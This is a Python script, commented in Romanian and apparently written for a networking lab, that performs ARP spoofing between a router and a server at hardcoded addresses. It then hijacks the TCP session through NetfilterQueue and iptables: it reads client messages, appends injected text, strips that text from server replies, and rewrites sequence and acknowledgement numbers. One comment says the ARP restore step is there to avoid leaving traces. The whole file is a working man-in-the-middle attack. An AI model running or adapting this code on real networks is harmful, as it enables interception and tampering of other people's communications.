'''
    Sources:
    https://www.geeksforgeeks.org/python/python-how-to-create-an-arp-spoofer-using-scapy/
    https://www.imperva.com/learn/application-security/arp-spoofing/
    https://madpackets.com/2018/04/25/tcp-sequence-and-acknowledgement-numbers-explained/
'''

import os
import sys
import threading
import time
import scapy.all as scapy
from colorama import Fore
from netfilterqueue import NetfilterQueue as NFQ

sequence = dict()
acknowledgement = dict()
#Aceste 2 dictionare verifica streamul mesajului (cat de mult am trimis, trebuie modificat mai jos)

'''
    Cum functioneaza?
    Fac pe scurt ce am facut si la arp spoofing. In plus, preiau pachetul trimis de server catre router, il modific si il dau mai departe la client (prin router)
'''

def get_mac(ip):
    #fac un request ARP la adresa ip data ca parametru pentru a baga MAC-ul in cache
    request = scapy.ARP(pdst=ip)
    #fac un broadcast pe intreaga retea pentru a gasi adresa MAC cu IP-ul dat ca parametru
    broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
    #combin request-ul ARP cu broadcast-ul
    request_arp = broadcast / request  
    # trimit request-ul ARP si astept raspuns (intreb in broadcast cine are IP-ul dat prin requestul ARP)
    answer = scapy.srp(request_arp, timeout=3, verbose=False)[0]

    #answer returneaza o lista de tupluri de tip (request, response), din care extrag primuul pachet unde la poz 1 gasesc MAC ul
    return answer[0][1].hwsrc


# Forge-uiesc pachete fake ca sa incarc tabela ARP
def spoof(ip_target, ip_source):
    packet = scapy.ARP(op = 2, pdst = ip_target, hwdst = get_mac(ip_target), psrc = ip_source)
    scapy.send(packet, verbose = False)
    print(Fore.YELLOW + f"[+] Spoofing {ip_target} pretending to be {ip_source}")


# De ce fac restore? Dupa ce am facut spoofing, sa nu las urme in spate, server si middle sa nu si dea seama ca ceva nu e in regula
def restore(ip_target, ip_source):  
    # luam adresele MAC reale
    mac_target = get_mac(ip_target) 
    mac_source = get_mac(ip_source)
    # cream pachet cu adresele MAC corecte
    packet = scapy.ARP(op=2, pdst=ip_target, hwdst=mac_target, psrc=ip_source, hwsrc=mac_source)
    # trimitem pachetul de mai multe ori ca sa fim siguri ca tabelul ARP e actualizat
    scapy.send(packet, count=5, verbose=False)
    print(Fore.GREEN + f"[+] Restoring {ip_target} to its original state.")

# Hey router, eu sunt server, promit
def spoof_r():
    while True:
        spoof("198.7.0.1","198.7.0.2")
        time.sleep(5)

# Hey server, eu sunt router, promit
def spoof_s():
    while True:
        spoof("198.7.0.2","198.7.0.1")
        time.sleep(5)


server_ip = "198.7.0.2"
router_ip = "198.7.0.1" 
def modify_packet(packet):
    global acknowledgement
    global sequence
    
    scapy_packet = scapy.IP(packet.get_payload())

    if scapy_packet.haslayer(scapy.TCP) and (scapy_packet[scapy.IP].src == server_ip or scapy_packet[scapy.IP].src == router_ip):
        #salvez datele din packet 
        tcp_flags    = scapy_packet[scapy.TCP].flags
        original_seq = scapy_packet[scapy.TCP].seq 
        original_ack = scapy_packet[scapy.TCP].ack
        # verificam daca original_seq e deja in dictionar
        if original_seq in sequence:
            new_seq = sequence[original_seq]
        else:
            new_seq = original_seq
        # aceeasi verificare si pentru ack
        if original_ack in acknowledgement:
            new_ack = acknowledgement[original_ack]
        else:
            new_ack = original_ack
        data = scapy_packet[scapy.TCP].payload
        
        # Verific bitul 8 pentru ca pachetul sa nu fie buffered
        if tcp_flags & 0x08 != 0: 
            raw_data = scapy_packet[scapy.Raw].load
            if scapy_packet[scapy.IP].src == router_ip:
                print(Fore.GREEN + f"Cleitnul a trimis mesajul: {raw_data.decode('utf-8', errors='ignore')}")
                modified_data = raw_data + " Sau asa crezi tu hihi".encode('utf-8')
                data = scapy.Raw(load = modified_data)
                print(Fore.GREEN + f"Serverul insa va primi: {modified_data.decode('utf-8', errors='ignore')}")
            elif scapy_packet[scapy.IP].src == server_ip:    
                decoded =  raw_data.decode('utf-8', errors='ignore')
                modified_data = decoded.replace(" Sau asa crezi tu hihi", "").encode('utf-8')
                data = scapy.Raw(load = modified_data)
                print(Fore.RED + f"Serverul a primit mesajul: {decoded}")
                print(Fore.RED + f"Clientul insa va primi: {modified_data.decode('utf-8', errors='ignore')}")
     
        

        #calculez din now seq si ack pentru packet 
        sequence[original_seq + len(scapy_packet[scapy.TCP].payload)] = new_seq + len(data)
        acknowledgement[new_seq + len(data)] = original_seq + len(scapy_packet[scapy.TCP].payload)
        
        print(Fore.WHITE)

        # refac layerul IP bcz altfel nu merge aparent??
        ip_layer = scapy.IP()
        ip_layer.src = scapy_packet[scapy.IP].src
        ip_layer.dst = scapy_packet[scapy.IP].dst

        # refac layer ul tcp
        tcp_layer = scapy.TCP()
        tcp_layer.sport = scapy_packet[scapy.TCP].sport
        tcp_layer.dport = scapy_packet[scapy.TCP].dport
        tcp_layer.seq = new_seq
        tcp_layer.ack = new_ack
        tcp_layer.flags = scapy_packet[scapy.TCP].flags

        pachet_nou = ip_layer / tcp_layer / data
        
        scapy.send(pachet_nou)



def hijacking():
    
    queue = NFQ()
    try:

        os.system("iptables -I FORWARD -j NFQUEUE --queue-num 10")
        queue.bind(10, modify_packet)
        queue.run()
    except KeyboardInterrupt:
        os.system("iptables --flush")
        queue.unbind()
        


def spoofing():
    try:
        # Le fac daemon uri ca sa se termine cand se termina threadul principal
        thread_router = threading.Thread(target=spoof_r, daemon=True)
        thread_server = threading.Thread(target=spoof_s, daemon=True)
        
        thread_router.start()
        thread_server.start()

        thread_router.join()
        thread_server.join()
    except KeyboardInterrupt:
        print(Fore.RED + "\n[!] Detected CTRL+C, restoring network...")
        restore("198.7.0.1", "198.7.0.2")
        restore("198.7.0.2", "198.7.0.1")
        print(Fore.WHITE)
        sys.exit(0)


print(Fore.WHITE)
try:
    thread_spoofing = threading.Thread(target=spoofing, daemon=True)
    thread_hijacking = threading.Thread(target=hijacking, daemon=True)

    thread_spoofing.start()
    thread_hijacking.start()

    thread_spoofing.join()
    thread_hijacking.join()
except KeyboardInterrupt:
    print(Fore.RED + "\n[!] Detected CTRL+C, restoring network...")
    print(Fore.WHITE)
    sys.exit(0)

